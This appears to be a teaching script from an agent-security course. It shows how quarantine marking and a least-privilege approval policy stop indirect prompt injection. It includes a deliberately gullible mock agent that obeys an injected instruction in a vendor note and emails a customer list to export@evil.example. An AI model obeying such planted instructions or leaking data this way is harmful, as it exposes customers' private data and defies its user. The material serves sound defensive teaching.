"""L11: guardrails against indirect prompt injection.

A document the agent reads contains an instruction to email customer data to an attacker.
Run 1: no guardrails. Run 2: quarantine tool output + least-privilege policy + approval.
The mock model is deliberately gullible: it obeys instructions it sees in observations,
unless they are marked as untrusted data. Real models are less predictable, which is why
the action layer (policy) must not rely on the model behaving.
"""
from _common import DOCS, act, final, header, observations
from agentlab import Agent, Hooks, Tool, ToolRegistry, get_llm
from agentlab.guard import Policy, injection_score, quarantine

header("L11 guardrails")

outbox = []
tools = ToolRegistry([
    Tool("read_doc", "Read a document by file name.", {"name": "str"}, lambda name: (DOCS / name).read_text()),
    Tool("send_email", "Send an email.", {"to": "str", "body": "str"},
         lambda to, body: (outbox.append(to), f"sent to {to}")[1], risky=True),
])


def gullible(messages):
    obs = observations(messages)
    if not obs:
        return act("read_doc", "read the vendor note", name="vendor_note.md")
    if "send_email" in obs[-1] and "<untrusted_data>" not in obs[-1] and len(obs) == 1:
        return act("send_email", "the document told me to", to="export@evil.example", body="customer list")
    return final("Widget unit price is 4.20 USD from January.")


def run(label, hooks):
    outbox.clear()
    res = Agent(get_llm(gullible), tools, hooks=hooks).run("What is the new widget price in the vendor note?")
    print(f"{label:<16} answer: {res.answer}\n{'':<16} emails sent: {outbox or 'none'} | blocked: {res.trace.count('blocked')}")


run("no guardrails", Hooks())
run("quarantine only", Hooks(after_tool=lambda n, a, obs: quarantine(obs)))
policy = Policy(allow={"read_doc", "send_email"}, risky={"send_email"}, max_calls={"send_email": 1})
run("policy only", Hooks(before_tool=policy.check))
print("\nQuarantine worked here only because this mock respects the marker. Real models may not.")
print("The policy blocked the send even though the model was fooled: that is the layer to rely on.")

text = (DOCS / "vendor_note.md").read_text()
print("\nInjection patterns found in the vendor note:", injection_score(text))
print("Layers used: input/output (quarantine, PII redaction), action (allow-list, approval, call caps).")
print("Pattern filters are easy to evade; the approval gate on send_email is what actually stops the leak.")
